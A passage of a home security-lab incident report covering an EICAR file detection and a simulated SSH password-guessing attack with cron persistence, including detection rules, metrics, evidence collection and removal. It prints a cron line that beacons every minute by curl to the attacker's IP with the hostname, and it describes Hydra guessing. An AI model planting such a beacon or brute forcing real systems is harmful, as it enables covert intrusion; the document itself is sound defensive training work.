  2. *Is the file what the hash says?* `Linux.Search.FileFinder` with upload (`F.DCE11BOOMA8F6`, 15:03:11): `/home/labadmin/Downloads/eicar.com`, 68 bytes, modified 14:25:27.080, **the same MD5, SHA-1 and SHA-256 Wazuh recorded at download time**, 68 of 68 bytes uploaded. The sample stays on the Velociraptor server; it was never copied to the laptop.
- **Removal:** a guarded one-liner on the victim checked the SHA-256 against the collected copy, then deleted the file (15:05:22); Wazuh recorded it as 553 `deleted` within the same second. The SIEM now holds the file's whole life: 100400 at 14:25:27, 553 at 15:05:22.
- **Case #5:** #439 merged into a new case, #440–#442 into it; IOCs 192.168.56.40 (`ip-dst`, TLP:AMBER) and the SHA-256 (TLP:CLEAR) added by hand; the file registered as evidence; closing note (question, answer, timeline, evidence, remediation, findings, verdict); asset *not compromised*; classification *Malicious-Code: Virus*; severity Medium; **closed about 15:11 UTC as *True positive without impact***.

![IRIS: Shuffle's verdict on the file alert, VirusTotal 65/73](screenshots/m7-3-2-iris-eicar-alert-virustotal.png)

![Discord: the enrichment, both block offers and the response](screenshots/m7-3-7-discord-eicar-enrichment-approval-response.png)

![Velociraptor: the file collected with its hashes](screenshots/m7-3-3-velociraptor-filefinder-eicar.png)

![Velociraptor: nothing ran from Downloads, no socket to .40](screenshots/m7-3-6-velociraptor-volatile-check.png)

![IRIS case #5: the collected file registered as evidence](screenshots/m7-3-4-iris-case5-evidence.png)

![IRIS case #5, closed](screenshots/m7-3-5-iris-case5-closed.png)

### Metrics

| Metric | Value |
|---|---|
| Time to detect, host (100400) | 71 ms |
| Time to detect, network (100202/100201 in Wazuh) | 3.6 s (Suricata 44 ms) |
| Phase gap (attack to replay) | about 16 min (lab RAM constraint) |
| Hash verdict (IRIS alert to Shuffle's comment) | 20 s |
| Time to respond (first replayed alert to approved block) | 2 min 15 s |
| Block duration | 601 s (600 s configured) |
| Time to close (first IRIS alert 14:41 to case closed about 15:11) | about 30 min, about 10 of them lost to the FileFinder trap below |
| Alerts → level 10+ → approvals → cases | 6 → 4 → 1 (plus 1 declined duplicate) → 1 |

### Other findings

- **Two "empty" results that were not evidence.** FileFinder returned no rows twice: its `LocalFilesystemOnly` default skips the victim's LVM root (device-mapper, major 252). This trap was already found in milestone 6 and written into the playbook; it came back because the scenario step was written without reading that playbook. Then the volatile-state query ran in the notebook of the FileFinder-only collection, where Velociraptor printed `source: Not found` above two empty tables. Both were caught before anything relied on them, and the closing note's claim was checked in the right collection. Backlog: a custom FileFinder with `LocalFilesystemOnly` off by default.
- **The network side names the source, not the file.** No ET Open rule matches a plain EICAR download; the MISP match and the `curl` signature say where it came from, the hash says what it is.
- **Late flow records again** opened a second block offer, this time from the guard's own ping. The de-duplication fix stays open.
- **Merging alerts into an existing IRIS case imports no IOCs:** .40 had to be added by hand.
- **The Velociraptor client is busy while connected,** as in scenario 2: 10 s of CPU in its first 6 min 54 s (server off), 28 min 18 s after 67 min 40 s, most of it after soc-tools came up at about 14:37 (about two thirds of a CPU).
- **Kali's display time zone is UTC−5,** not UTC as the plan says (its web server logged 09:25 for 14:25 UTC). The clock itself is right, and the scripts print UTC.

### Session end

Shuffle's session-end routine: 0 waiting and 0 executing runs; **3 of 55 run records held the responder password** (the file alert's run and the 14:25 `http` alert's run, which offered nothing, and the run answered with Stop; the approved run was clean) and were deleted; indices merged; all six secrets found nowhere; Shuffle stopped. The hunt output and the victim's Suricata extract went to `_incoming/` (not in the repository). Shutdown 15:21–15:22 UTC with snapshots `m7-s3-done-2026-12-11` on aegis-victim, soc-tools and Wazuh-SOC. Hands-on time: about 1 h 30 min.

Scenario 3 touches the security operations and incident response material in CompTIA CySA+ CS0-004: file-based and network-based indicators, file integrity monitoring as an endpoint control, threat-intelligence and hash-reputation enrichment, validating a detection with a benign sample, approval-gated containment, evidence acquisition with hashing and chain of custody, eradication with verification, and case documentation.

## Scenario 5: password guessing that succeeds, then cron persistence with a beacon

**Run:** preparation 2026-12-11 15:32–15:45 UTC; lab session 2026-12-11 23:33 to 2026-12-12 01:25 UTC (phase 1 23:33–23:52, phase 2 23:54–01:25). **Case:** IRIS #6, closed about 01:13 UTC as *True positive with impact*. **Playbook:** [account-compromise-cron-persistence.md](../playbooks/account-compromise-cron-persistence.md). **Attack and removal scripts:** [scenarios/5-cron-persistence](../scenarios/5-cron-persistence/README.md).

**Decisions (the user's, before the run, all four recommended options):**

1. **Access: guess, then succeed.** A throwaway account `deploy` with a weak password the user set (never written down, not in the chat), standing in for a forgotten service account. Hydra makes 12 wrong guesses, then the attacker logs in with the right one. This answers scenario 1's open question: what if the brute force had worked?
2. **Payload: a beacon.** The cron job runs `curl` against Kali every minute, the way C2 malware checks in, and a small web server on Kali answers it.
3. **Response: collect, then a reviewed script.** Velociraptor collects the evidence while the job still exists; the usual approved block of the source; then a guarded script removes the crontab and deletes the account.
4. **A new rule, 100209:** a successful SSH login from a MISP-listed IP. Wazuh's own 5715 ("sshd: authentication success") is level 3, and the network side (100200, "SSH traffic from a MISP IP") can't tell a failed guess from a login that worked.

**The attack** ([attack-cron-persistence.sh](../scenarios/5-cron-persistence/attack-cron-persistence.sh), on Kali, five guards): Hydra, 12 passwords for `deploy`, 4 parallel tasks; then `ssh` with password authentication only, where the user typed the real password at ssh's own prompt; one non-interactive command checked the hostname and appended this line to the user's crontab:

```
* * * * * curl -s -m 5 -o /dev/null "http://192.168.56.40:8080/beacon?h=$(hostname)"
```

The script then waited for two check-ins and stopped its web server, and Kali was shut down at once, so later beacons had nowhere to go.

### Before the attack: rule 100209

| Part | Where | Details |
|---|---|---|
| Rule 100209 | Wazuh-SOC, in [misp_ioc_rules.xml](../wazuh/manager/rules/misp_ioc_rules.xml) | Child of 5715, `srcip` on the MISP list → level 12, T1078 and T1021.004 |
| Test `access-logtest.txt` | [wazuh/manager/tests](../wazuh/manager/tests/README.md) | A real login from .1 → 5715 only; a password login and a key login from .40 → 100209. Expected output written before the test ran: PASS |
| Test `access-sequence-logtest.txt` | same | 10 failures, then a success, from .40: **5763 fires on the 8th failure and the success is named 40112** ("Multiple authentication failures followed by a success", level 12). Stock rules load before local ones, so after failures 40112 wins and 100209 covers the quiet case, a stolen password used once |

The three older test sets (milestone 2 MISP, step 0 accounts, scenario 2 scan) still passed before the manager restarted.

### Detection (phase 1, soc-tools off)

| Time (UTC) | Event | Alert (level) | Delay |
|---|---|---|---|
| 23:46:50.691 | Hydra starts (Kali's clock; the victim's runs about 0.8 s ahead) | | |
| 23:46:53.105 | First SSH record from the MISP-listed IP; the guard ping | 100200 (10), 100202 GPL ICMP PING (12) | about 2.4 s |
| 23:46:56.8 | `ET SCAN Potential SSH Scan`, `ET SCAN LibSSH Based Frequent SSH Connections` | 100202 (12) × 2 | |
| 23:46:58.790 | 8th failed password (23:46:58.072) | **5763** brute force (10) | 0.7 s |
| 23:47:02.8 | `PAM 2 more authentication failures` × 4 | 2502 (10) × 4 | |
| 23:47:12.561 → **23:47:12.802** | `Accepted password for deploy from 192.168.56.40 port 51892` | **40112** (12) | **0.24 s** |
| 23:47:13.058 → **23:47:13.105** | `crontab[2407]: (deploy) REPLACE (deploy)`; real-time file monitoring of `/var/spool/cron/crontabs` | **100312** cron file added (10) | **0.05 s** |
| 23:48:02.8, 23:49:04.8 | Beacons 1 and 2, answered by Kali | 100202 ET HUNTING curl to dotted quad (12) + 100201 `http` (10), each | 1–2 s |
| 23:51:22, 23:52:53, 23:52:57 | Three beacon SYNs with no answer (Kali already off, its MAC still cached on the victim), written at the TCP timeout | 100201 `flow` (10) × 3 | |

**The hunt found 58 alerts (7 of them from creating the account at 23:42), 23 at level 10 or more in the attack window.** Two things the table doesn't show:

- **The cron alert has no diff.** `report_changes` records no difference for a *new* file, so 100312 says where and when, not what the job runs. The command came from the endpoint collection.
- **Wazuh never saw the job run.** Cron's per-minute `CMD` lines are below the alert level; only the network side (the beacons) proved that it executed. With Kali off, it kept running silently.

![Wazuh: the 25 alerts of scenario 5, from the guessing at 02:46 to the removal at 03:50 (Riyadh time)](screenshots/m7-5-1-wazuh-cron-persistence-alerts.png)

### Response, investigation and closure (phase 2, Kali off, soc-tools on)

- **Replay:** soc-tools up at about 23:55; Shuffle started 23:56:28, backend ready after 46 s. `minisoc-replay.py --since 2026-12-11T23:46:50 --until 2026-12-12T00:05`: **23 in scope, 23 of 23 sent** (IRIS alerts #443–#465); the setup alert 100300 (account created at 23:42) stays outside the window.
- **Containment:** the first offer (the 23:40–23:50 slice) **approved 00:01:48**: `PUT /active-response` by `shuffle-responder`, rule 651 on the victim the same second. The late flow records fell into the next slice and produced a **second offer, answered Stop** (duplicate). **The block lifted only at 00:23:59, after 1,331 s instead of 600 s** (cause below).
- **Case #6:** #457 (40112) merged into a new case, the other 22 into it; IOCs `192.168.56.40` (`ip-src`), `http://192.168.56.40:8080/beacon` (`url`) and `/var/spool/cron/crontabs/deploy` (`filename`), TLP:AMBER; asset aegis-victim **compromised**; severity High.
- **Investigation (Velociraptor), one collection** `F.DCE99PONK1VFA` following [investigate-endpoint-velociraptor.md](../playbooks/investigate-endpoint-velociraptor.md): `Linux.Sys.Pslist`, `Linux.Network.NetstatEnriched` (every state), `Linux.Sys.Crontab`, `Linux.Syslog.SSHLogin`, `Linux.Sys.LastUserLogin`, `Linux.Sys.BashHistory`, `Linux.Sys.Users`, `Custom.MiniSOC.AccountAudit` and `Linux.Search.FileFinder` uploading `auth.log`, `syslog` and the Wazuh agent's `active-responses.log` and `ossec.log` (`LocalFilesystemOnly` N). It waited 14 min 45 s in *Scheduled* (below), then ran in 1.03 s: 594 rows, 22 files. The export was read offline:
  - **auth.log:** 12 × `Failed password for deploy from 192.168.56.40` in 5 s, then `Accepted password` at 23:47:12.561; the session lasted **0.5 s** (one command).
  - **The crontab:** 260 bytes, SHA-256 `a1be91f5…ab133`, the one `curl` line. Shuffle had already looked the hash up: *VirusTotal: no record*.
  - **syslog:** the job ran **16 times** by 00:42 (23 by the removal).
  - **What the usual places missed:** no `wtmp` login and no shell history for `deploy`. A login that runs one command gets no terminal, so `last` and `.bash_history` stay empty; `auth.log` and the SIEM are the record.
  - **State:** no process of `deploy`, no socket to .40, no sudoers rule; the account could still log in with its password.
- **Removal** ([remove-cron-persistence.sh](../scenarios/5-cron-persistence/remove-cron-persistence.sh)): guards (host, root, UID 1001, **the crontab byte-for-byte the collected copy**), state before, archive `/root/deploy-account-20261212T005046Z.tar.gz`, then **locked and expired 00:50:46.777, crontab removed 00:50:46.781, a running beacon ended 00:50:47.797, `userdel -r` 00:50:47.859**. Wazuh recorded it: two `cron … Authentication failure` (2501) 18 ms after the lock (cron tried to start the job and PAM refused it), **100312 deleted** at 00:50:47.969, **100301** at 00:50:50.831; both reached IRIS live and were merged into the case (25 alerts).
- **Closure:** evidence registered (the crontab, the Velociraptor export, the removal archive, each with its SHA-256); both tasks done; the closing note saved as a case note; classification *Intrusion: Unprivileged Account Compromise*; **closed about 01:13 UTC as *True positive with impact***.

![Velociraptor: the planted crontab, parsed (note the user column)](screenshots/m7-5-2-velociraptor-crontab-deploy.png)

![Discord: the cron alert's hash lookup, the beacons and the second (duplicate) block offer](screenshots/m7-5-6-discord-cron-enrichment-second-offer.png)

![Discord: the removal recorded live](screenshots/m7-5-7-discord-removal-alerts.png)

![IRIS case #6: the evidence with hashes](screenshots/m7-5-3-iris-case6-evidence.png)

![IRIS case #6: the closing note](screenshots/m7-5-4-iris-case6-closing-note.png)

![IRIS case #6, closed](screenshots/m7-5-5-iris-case6-closed.png)

### Metrics

| Metric | Value |
|---|---|
| Time to detect, network (first level-10 alert after Hydra started) | about 2.4 s |
| Time to detect, brute force on the host (5763) | 8.1 s after the start (0.7 s after the 8th failure) |
| **Time to detect the successful login (40112)** | **0.24 s** |
| **Time to detect the persistence (100312)** | **0.05 s** |
| Phase gap (first alert 23:46:53 to first replayed IRIS alert about 00:00:16) | about 13 min (lab RAM constraint) |
| Time to respond (first replayed alert to approved block) | about 1.5 min |
| Block duration | 1,331 s (600 s configured; vCPU stall, below) |
| Evidence collection | requested 00:27:19, ran 00:42:05 (waited 14 min 45 s; 1.03 s to run) |
| Removal | 1.2 s (00:50:46.675 to 00:50:47.877) |
| Time to close (first IRIS alert to case closed about 01:13) | about 73 min, of which about 15 min waiting for the collection and about 16 min for the hung tools VM |
| Alerts → level 10+ → approvals → cases | 51 in the attack hunt (58 minus 7 from the setup) → 25 (23 replayed, 2 live from the removal) → 1 (plus 1 declined duplicate) → 1 |

### Other findings

- **Late containment, stuck collection and a hung tools VM had one cause: VirtualBox stopped running one virtual CPU.** The victim's kernel logged `soft lockup - CPU#1 stuck for …` ten times this boot, up to **1,110 s**, with `clocksource: Long readout interval` of the same length; `syslog` has no line at all from 00:04:01 to 00:23:59, and the Wazuh agent's `firewall-drop delete` ran at **00:23:59**, the moment CPU 1 came back; cron and the Velociraptor client resumed at the same moments. soc-tools showed the same pattern (CPU#1, 21–28 s, seven times) until its guest stopped answering at about 00:57 UTC; its `VBox.log` shows NEM mode (VirtualBox running on Hyper-V, because Memory Integrity is on), missed heartbeats, `TM: Giving up catch-up attempt at a 70 s lag`, and no heartbeat after 00:57:25. It was reset at about 01:10 (IRIS and Shuffle recovered without loss). The 4-vCPU Wazuh-SOC stayed clean. This very likely also explains scenario 2's 134 s late unblock and milestone 6's soft lockup. The laptop had 2.6–3.4 GB free, so not RAM. Backlog: 1 vCPU for the victim and soc-tools, Windows power throttling for `VBoxHeadless.exe`, the guests' clocksource.
- **Velociraptor artifacts that need checking against the raw file:** `Linux.Sys.Crontab` reads a user crontab as if it were a system crontab with a user column, so it shows *User* `curl` and drops `curl` from the command (and lists the file twice); `Linux.Syslog.SSHLogin` returned nothing, apparently because Ubuntu 24.04's rsyslog writes RFC 3339 times (`2026-12-11T23:47:12.561041+00:00`) instead of `Dec 11 23:47:12`.
- **`firewall-drop` only drops traffic *from* the blocked IP** (INPUT and FORWARD): the victim kept sending beacon SYNs while .40 was blocked. Removing the cron job is what stops a C2 channel; a block only cuts the replies.
- **Shuffle's hash lookup ran on the crontab** (from the file-integrity alert): VirusTotal had no record. Only the hash leaves the lab, never the file.
- **After midnight UTC, Wazuh compresses the previous day's alert file** (`ossec-alerts-11.json.gz`); a query that reads only `.json` silently misses it.
- **IRIS's `error 0`** on a case update meant no answer at all: the tools VM had stalled under the request.

### Session end

Victim measured before shutdown: the Velociraptor client used **56 min 14 s of CPU in 1 h 26 min** of uptime (about 65 % of a core), 10 soft lockups. Shuffle's session-end routine after the reset: 0 waiting, 0 executing; **24 of 77 run records held the responder password** (22 replayed runs that weren't an approved Continue, among them the Stop run, and the 2 live removal alerts' runs; the approved run was clean) and were deleted; indices merged; all six secrets found nowhere; Shuffle stopped. Evidence on the laptop in `_incoming/` (not in the repository): the hunt output, the Velociraptor export and its unpacked copy, the console screenshots and soc-tools' `VBox.log`. Snapshots `m7-s5-done-2026-12-12` on aegis-victim (01:04), soc-tools (01:25) and Wazuh-SOC (01:25). Hands-on time: about 2 h 5 min (13 min preparation, 1 h 52 min in the lab, about 30 min of it the stalls and the reset).

Scenario 5 touches the CompTIA CySA+ CS0-004 material on credential attacks and valid-account abuse (T1110, T1078), persistence (T1053.003) and command-and-control indicators (T1071.001), correlating host and network evidence, writing and regression-testing a detection rule, order of volatility and evidence acquisition before eradication, verified eradication, and documenting an incident with impact.
